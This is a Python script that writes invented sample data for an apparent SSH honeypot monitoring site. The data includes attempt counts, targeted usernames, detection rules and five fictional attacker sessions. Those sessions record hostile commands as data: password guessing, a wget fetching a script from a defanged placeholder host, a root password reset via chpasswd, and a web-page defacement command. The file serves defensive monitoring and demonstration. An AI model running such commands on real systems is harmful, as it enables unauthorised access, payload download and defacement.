"""Writes made-up data so the site can be shown before any real data exists.

Every value here is invented. Addresses come from ranges reserved for
documentation. The real export must write this same shape.
"""
import json
from datetime import date, timedelta
from pathlib import Path

OUT = Path(__file__).parent / "site" / "data" / "watch.json"

DAILY = [112, 148, 97, 131, 264, 188, 120, 143, 109, 351, 226, 137, 118, 156]
USERNAMES = {"root": 961, "admin": 402, "ubuntu": 173, "test": 139, "user": 118, "oracle": 86, "postgres": 74, "git": 51}
RULES = [
    ("ssh_bruteforce", "Brute force", "T1110.001", "Password Guessing", 31),
    ("login_then_commands", "Login, then commands", "T1059.004", "Unix Shell", 14),
    ("many_usernames", "One source, many usernames", "T1110", "Brute Force", 9),
    ("download_attempt", "Attempted download", "T1105", "Ingress Tool Transfer", 6),
]


def login(at, username, password, accepted=False):
    return {"at": at, "kind": "login", "username": username, "password": password, "accepted": accepted}


def command(at, text):
    return {"at": at, "kind": "command", "text": text}


def download(at, url):
    return {"at": at, "kind": "download", "text": url}


SESSIONS = [
    {
        "id": "sample-01", "started_at": "2026-12-24T03:12:08Z", "duration_s": 41, "source": "203.0.113.x",
        "alerts": ["ssh_bruteforce", "login_then_commands", "download_attempt"],
        "steps": [
            login(1, "root", "123456"), login(3, "root", "root"), login(5, "root", "12345678"),
            login(7, "root", "qwerty"), login(9, "root", None), login(12, "root", "password", True),
            command(14, "uname -a"), command(17, "cat /proc/cpuinfo | grep model"),
            command(23, "wget hxxp://198[.]51[.]100[.]x/setup.sh"), download(24, "hxxp://198[.]51[.]100[.]x/setup.sh"),
        ],
    },
    {
        "id": "sample-02", "started_at": "2026-12-23T18:40:55Z", "duration_s": 28, "source": "198.51.100.x",
        "alerts": ["ssh_bruteforce", "many_usernames"],
        "steps": [
            login(1, "ubuntu", "ubuntu"), login(4, "oracle", "oracle"), login(7, "postgres", "postgres"),
            login(11, "test", "test"), login(15, "git", "123456"), login(19, "user", None), login(24, None, None),
        ],
    },
    {
        "id": "sample-03", "started_at": "2026-12-22T09:05:31Z", "duration_s": 66, "source": "192.0.2.x",
        "alerts": ["login_then_commands"],
        "steps": [
            login(2, "admin", "admin", True), command(9, "id"), command(21, "ls -la /home"),
            command(38, 'echo "root:[hidden]" | chpasswd'), command(60, "exit"),
        ],
    },
    {
        "id": "sample-04", "started_at": "2026-12-20T22:17:02Z", "duration_s": 19, "source": "203.0.113.x",
        "alerts": ["login_then_commands"],
        "steps": [
            login(1, "root", "admin", True),
            command(6, "echo '<script>alert(\"hello\")</script>' > /var/www/html/index.html"),
        ],
    },
    {
        "id": "sample-05", "started_at": "2026-12-20T14:51:44Z", "duration_s": 7, "source": "198.51.100.x",
        "alerts": [],
        "steps": [login(2, "admin", None), login(5, "admin", None)],
    },
]


def build():
    total = sum(DAILY)
    first = date(2026, 12, 11)
    return {
        "schema": 1,
        "mode": "sample",
        "delay_hours": 24,
        "totals": {"attempts": total, "sessions": 743, "accepted": 17, "alerts": sum(r[4] for r in RULES)},
        "daily": [{"date": str(first + timedelta(days=i)), "attempts": n} for i, n in enumerate(DAILY)],
        "usernames": [{"name": k, "attempts": v} for k, v in USERNAMES.items()],
        "usernames_hidden": total - sum(USERNAMES.values()),
        "rules": [
            {"rule": r, "name": n, "technique": t, "technique_name": tn, "alerts": c} for r, n, t, tn, c in RULES
        ],
        "sessions": SESSIONS,
    }


if __name__ == "__main__":
    data = build()
    assert data["usernames_hidden"] >= 0
    OUT.write_text(json.dumps(data, indent=1) + "\n", encoding="utf-8")
    print(f"wrote {OUT}: {data['totals']}")
